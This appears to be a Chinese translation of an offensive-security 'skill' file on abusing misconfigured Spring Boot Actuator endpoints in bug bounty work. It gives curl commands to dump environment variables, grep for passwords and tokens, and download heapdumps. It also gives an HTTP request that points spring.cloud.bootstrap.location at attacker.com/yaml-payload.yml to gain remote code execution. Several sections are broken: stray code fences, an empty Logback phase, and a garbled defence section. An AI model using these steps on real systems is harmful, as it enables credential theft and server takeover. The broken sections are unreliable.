---
name: spring-boot-actuator-abuse
title: Spring Boot Actuator 滥用
description: 识别并利用配置错误的 Spring Boot Actuator 端点。本技能涵盖如何提取敏感配置详情、堆转储、环境变量，并最终通过 `spring-cloud-starter` 漏洞升级到远程代码执行（RCE）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [spring-boot, actuator, information-disclosure, rce, bug-hunting, java, web-security]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/spring-boot-actuator-abuse/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Spring Boot Actuator 滥用

## 使用场景
- 在审计暴露监控与管理端点（通常为 `/actuator`）的 Java Spring Boot 应用时。
- 用于提取敏感环境变量、隐藏凭据，或在启用 Spring Cloud 路由时尝试实现 RCE。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 及常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别 Actuator 端点

```bash
# curl -s http://target.com/actuator/ | jq .
curl -s http://target.com/actuator/env | jq .
curl -s http://target.com/actuator/mappings | jq .
```

### 阶段 2：提取敏感信息

```bash
# curl -s http://target.com/actuator/env | grep -i "password\|secret\|key\|token" 

# curl -O http://target.com/actuator/heapdump
jhat heapdump # ```

### 阶段 3：通过 `spring-cloud-starter`（SnakeYAML）实现 RCE

```http
# POST /actuator/env HTTP/1.1
Host: target.com
Content-Type: application/json

{"name":"spring.cloud.bootstrap.location","value":"http://attacker.com/yaml-payload.yml"}

# POST /actuator/refresh HTTP/1.1
Host: target.com
Content-Type: application/json
```

### 阶段 4：利用 Logstash / Logback 配置

```bash
# ```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Discover Actuator ] --> B{Sensitive Exposed ]}
    B -->|Yes| C[Dump Data ]
    B -->|No| D[Check Cloud ]
    D -->|Post Allowed | E[Exploit RCE ]
```


## 🔵 蓝队检测与防御
- **禁用/限制端点**：**网络分段**：**依赖更新**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Spring Boot Actuator 滥用 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 💰 行业赏金支付统计（2024-2025）

| 公司/平台 | 支付总额 | 单笔最高 | 年份 |
|-----------------|------------|---------------|------|
| **Google VRP** | $17.1M | $250,000（CVE-2025-4609 Chrome 沙箱逃逸） | 2025 |
| **Microsoft** | $16.6M | （未披露） | 2024 |
| **Google VRP** | $11.8M | $100,115（Chrome MiraclePtr Bypass） | 2024 |
| **HackerOne（所有项目）** | $81M | $100,050（加密货币公司） | 2025 |
| **Meta/Facebook** | $2.3M | 最高 $300K（移动端代码执行） | 2024 |
| **Crypto.com（HackerOne）** | $2M 项目 | 最高 $2M | 2024 |
| **1Password（Bugcrowd）** | 最高 $1M | $1M（Bugcrowd 史上最高） | 2024 |
| **Samsung** | 最高 $1M | $1M（严重移动端缺陷） | 2025 |

**关键结论**：仅 Google 一家在 2025 年就支付了 $17.1M——同比增长 40%。Microsoft 支付了 $16.6M。
行业支付在增加，而非减少。HackerOne 上的严重漏洞平均赏金：$3,700（2023 年）。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- HackTricks：[Spring Boot Penetration Testing](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/spring-boot)
- Veracode：[Exploiting Spring Boot Actuators](https://www.veracode.com/blog/research/exploiting-spring-boot-actuators)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/spring-boot-actuator-abuse/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
